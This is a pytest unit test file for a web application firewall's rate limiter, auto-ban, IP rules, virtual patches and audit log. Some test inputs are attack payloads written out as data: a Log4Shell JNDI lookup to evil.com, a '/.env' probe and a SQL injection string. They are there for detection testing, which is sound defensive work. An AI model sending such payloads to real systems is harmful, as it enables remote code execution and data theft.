"""
Unit Tests for Sliding-Window Rate Limiter, Auto-Ban, Hybrid Rules, and SQLite Audit Store
"""
import pytest
from zorowaf.core.rate_limiter import RateLimiter
from zorowaf.core.rules import HybridRuleEngine
from zorowaf.core.storage import AuditStorage


def test_rate_limiter_sliding_window():
    rl = RateLimiter(max_requests=3, window_seconds=60)
    ip = "203.0.113.10"

    assert rl.check_rate_limit(ip)[0] is True
    assert rl.check_rate_limit(ip)[0] is True
    assert rl.check_rate_limit(ip)[0] is True

    allowed, remaining, retry_after = rl.check_rate_limit(ip)
    assert allowed is False
    assert remaining == 0
    assert retry_after >= 1
    assert rl.total_rate_limited == 1


def test_rate_limiter_auto_ban_and_unban():
    rl = RateLimiter(max_requests=100, window_seconds=60, auto_ban_strikes=3, auto_ban_duration=120)
    ip = "198.51.100.77"

    assert rl.record_attack_strike(ip) is False
    assert rl.record_attack_strike(ip) is False
    assert rl.record_attack_strike(ip) is True

    is_banned, info = rl.is_banned(ip)
    assert is_banned is True
    assert info is not None
    assert info["retry_after"] > 0

    assert rl.unban_ip(ip) is True
    assert rl.is_banned(ip)[0] is False


def test_hybrid_rule_engine_ip_cidr_policies():
    engine = HybridRuleEngine()
    engine.add_ip_block("192.0.2.0/24")
    engine.add_ip_allow("10.10.10.5")

    assert engine.check_ip_policy("192.0.2.45") == "BLOCK"
    assert engine.check_ip_policy("10.10.10.5") == "ALLOW"
    assert engine.check_ip_policy("8.8.8.8") is None

    assert engine.remove_ip_block("192.0.2.0/24") is True
    assert engine.check_ip_policy("192.0.2.45") is None


def test_hybrid_virtual_patch_rules():
    engine = HybridRuleEngine()

    log4j = engine.match_virtual_patches([("header:user-agent", "${jndi:ldap://evil.com/x}")])
    assert log4j is not None
    assert log4j["rule_id"] == "VP-LOG4SHELL-001"
    assert log4j["attack_type"] == "RCE_JNDI"

    dotenv = engine.match_virtual_patches([("path", "/.env")])
    assert dotenv is not None
    assert dotenv["rule_id"] == "VP-SENSITIVE-002"

    # Custom runtime rule
    engine.add_rule("CUSTOM-001", "Block Secret Debug Header", "CUSTOM_RULE", r"x-debug-bypass", "HIGH")
    custom = engine.match_virtual_patches([("header:x-custom", "x-debug-bypass")])
    assert custom is not None
    assert custom["rule_id"] == "CUSTOM-001"


def test_sqlite_audit_storage_persistence_and_csv(tmp_path):
    db_file = tmp_path / "test_audit.db"
    store = AuditStorage(db_path=db_file)

    store.log_event({
        "incident_id": "ZWAF-TEST-001",
        "timestamp": "2026-12-17 12:00:00",
        "client_ip": "1.2.3.4",
        "method": "POST",
        "path": "/login",
        "verdict": "BLOCK",
        "attack_type": "SQLI",
        "confidence": 0.99,
        "location": "body_json.username",
        "payload": "' OR 1=1--",
        "normalized_payload": "' OR 1=1--",
        "latency_ms": 0.25,
        "explanation": "SQLi detected",
        "features": {"entropy": 3.1},
    })

    events = store.get_recent_events(limit=10)
    assert len(events) == 1
    assert events[0]["incident_id"] == "ZWAF-TEST-001"
    assert events[0]["features"]["entropy"] == 3.1

    csv_text = store.export_csv(limit=10)
    assert "ZWAF-TEST-001" in csv_text
    assert "SQLI" in csv_text
